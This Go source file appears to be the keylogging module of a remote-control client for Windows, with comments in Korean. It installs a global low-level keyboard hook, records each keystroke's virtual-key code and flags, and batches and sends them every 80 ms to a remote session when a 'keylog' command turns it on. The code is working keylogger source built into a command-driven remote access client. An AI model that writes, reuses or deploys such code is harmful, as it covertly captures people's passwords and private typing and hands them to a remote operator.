package main

import (
	"encoding/json"
	"log"
	"runtime"
	"sync"
	"syscall"
	"time"
	"unsafe"

	"rhkwp/protocol"
)

var (
	setHook  = user32dll.NewProc("SetWindowsHookExW")
	nextHook = user32dll.NewProc("CallNextHookEx")
	unhook   = user32dll.NewProc("UnhookWindowsHookEx")

	getMsg        = user32dll.NewProc("GetMessageW")
	postMsgThread = user32dll.NewProc("PostThreadMessageW")
	getTid        = kernel32.NewProc("GetCurrentThreadId")
)

const (
	whKBLL = 13     // WH_KEYBOARD_LL
	wmQuit = 0x0012 // WM_QUIT
)

// KBDLLHOOKSTRUCT (amd64, 24B) — vkCode/scanCode/flags/time는 DWORD, dwExtraInfo는 ULONG_PTR
type kbll struct {
	Vk, Sc, Fl, Tm uint32
	Ex             uintptr
}

type keyEvt struct {
	Vk uint16 `json:"vk"`
	Fl uint32 `json:"fl"`
}

type klStart struct {
	hk  uintptr
	tid uint32
	err error
}

var (
	klMu   sync.Mutex
	klHk   uintptr
	klTid  uint32
	klDone chan struct{}
	klQ    = make(chan keyEvt, 1024)
)

var klCB = syscall.NewCallback(klProc)

// klHook는 전용 스레드를 고정해 훅을 설치하고, 같은 스레드에서 메시지 펌프를 돌린다.
// ponytail: WH_KEYBOARD_LL 콜백은 설치 스레드 메시지 큐로 배달되므로 GetMessage 펌프 필수
func klHook(res chan klStart) {
	runtime.LockOSThread()
	tid, _, _ := getTid.Call()
	hk, _, e := setHook.Call(whKBLL, uintptr(klCB), 0, 0) // mod=0: 현재 프로세스
	if hk == 0 {
		res <- klStart{err: e}
		return
	}
	res <- klStart{hk: hk, tid: uint32(tid)}
	var m [48]byte
	for {
		r, _, _ := getMsg.Call(uintptr(unsafe.Pointer(&m[0])), 0, 0, 0)
		if r == 0 || int32(r) < 0 { // WM_QUIT 또는 오류(-1)
			return
		}
	}
}

// klProc는 LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) — 콜백 인자는 정확히 3개
func klProc(nCode, wParam uintptr, lp unsafe.Pointer) uintptr {
	if nCode == 0 && lp != nil { // HC_ACTION
		var ks kbll
		copy(unsafe.Slice((*byte)(unsafe.Pointer(&ks)), unsafe.Sizeof(ks)),
			unsafe.Slice((*byte)(lp), unsafe.Sizeof(ks)))
		// ponytail: 큐 포화 시 드롭 — 훅 콜백이 절대 블로킹되면 시스템이 훅을 강제로 제거한다.
		select {
		case klQ <- keyEvt{uint16(ks.Vk), ks.Fl}:
		default:
		}
	}
	r, _, _ := nextHook.Call(0, nCode, wParam, uintptr(lp)) // hhk는 무시됨(MSDN)
	return r
}

func (c *client) keylog(args map[string]any) (bool, any) {
	on, _ := args["on"].(float64)
	klMu.Lock()
	defer klMu.Unlock()
	if on == 1 {
		if klHk != 0 { // 이미 실행 중
			return true, nil
		}
		klDone = make(chan struct{})
		res := make(chan klStart, 1)
		go klHook(res)
		st := <-res
		if st.err != nil {
			return false, map[string]string{"err": st.err.Error()}
		}
		klHk, klTid = st.hk, st.tid
		go klWorker(c, klDone)
		return true, nil
	}
	if klHk == 0 { // 이미 중지
		return true, nil
	}
	// ponytail: 언훅 후 klWorker의 드레인 루프가 잔여 버퍼를 c로 1회 플러시한다 (stop 반환은 드레인 완료를 보장하지 않음)
	hk, tid := klHk, klTid
	if r, _, e := unhook.Call(hk); r == 0 {
		return false, map[string]string{"err": e.Error()}
	}
	klHk, klTid = 0, 0
	close(klDone)
	postMsgThread.Call(uintptr(tid), uintptr(wmQuit), 0, 0) // 펌프 스레드 종료
	return true, nil
}

func klWorker(c *client, done chan struct{}) {
	tk := time.NewTicker(80 * time.Millisecond)
	defer tk.Stop()
	buf := make([]keyEvt, 0, 128)
	flush := func() {
		if len(buf) == 0 {
			return
		}
		a, err := json.Marshal(buf)
		if err == nil {
			sid, _ := c.getSession()
			if err := c.send(&protocol.Msg{T: protocol.TEvt, SID: sessionHex(sid), A: a}); err != nil {
				log.Printf("evt: %v", err)
			}
		}
		buf = buf[:0]
	}
	for {
		select {
		case e := <-klQ:
			if len(buf) < 128 {
				buf = append(buf, e)
			}
			if len(buf) >= 128 {
				flush()
			}
		case <-tk.C:
			flush()
		case <-done:
			for { // 잔여 이벤트 1회 배치로 드레인
				select {
				case e := <-klQ:
					if len(buf) < 128 {
						buf = append(buf, e)
					}
				default:
					flush()
					return
				}
			}
		}
	}
}
